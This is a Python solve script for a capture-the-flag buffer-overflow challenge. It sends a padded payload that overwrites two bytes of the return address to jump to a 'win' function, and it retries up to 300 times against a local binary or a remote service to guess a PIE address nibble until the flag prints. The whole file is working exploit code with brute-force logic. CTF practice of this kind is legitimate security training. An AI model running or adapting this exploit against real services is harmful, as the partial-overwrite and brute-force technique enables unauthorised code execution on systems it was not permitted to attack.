#!/usr/bin/env python3
"""ASCII BOF CTF exploit: 2-byte ret overwrite + PIE nibble brute force.

Usage:
    python3 solve.py                 # local executable ./main, flag.txt in this folder
    python3 solve.py HOST PORT       # remote socat service
"""
import argparse
import socket
import subprocess
from pathlib import Path

HERE = Path.cwd()  # run from the directory containing main and flag.txt
PAYLOAD = b'A' * 0x18 + b'\x41\x63'   # ret to win+5 (0x133e), guess PIE nibble 5


def attempt_local():
    proc = subprocess.run(
        [str(HERE / 'main')], input=PAYLOAD, cwd=HERE,
        capture_output=True, timeout=3,
    )
    return proc.stdout


def attempt_remote(host, port):
    with socket.create_connection((host, port), timeout=3) as sock:
        sock.settimeout(2)
        data = sock.recv(4096)  # wait for "Welcome!" before sending data
        sock.sendall(PAYLOAD)
        while True:
            try:
                chunk = sock.recv(4096)
            except (ConnectionResetError, socket.timeout):
                break
            if not chunk:
                break
            data += chunk
            if b'Flag is ' in data:
                break
        return data


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('host', nargs='?')
    parser.add_argument('port', nargs='?', type=int)
    parser.add_argument('--max-attempts', type=int, default=300)
    args = parser.parse_args()
    if (args.host is None) != (args.port is None):
        parser.error('Supply both HOST and PORT, or neither for local testing')

    for i in range(1, args.max_attempts + 1):
        try:
            data = attempt_remote(args.host, args.port) if args.host else attempt_local()
        except (OSError, TimeoutError, subprocess.TimeoutExpired) as exc:
            print(f'[{i}] transient error: {exc}')
            continue
        if b'Flag is ' in data:
            print(f'[+] Successful on attempt {i}')
            print(data.decode(errors='replace'), end='')
            return
        if i % 10 == 0:
            print(f'[-] {i} attempts; retrying...', flush=True)
    raise SystemExit('[-] No success after all attempts')


if __name__ == '__main__':
    main()
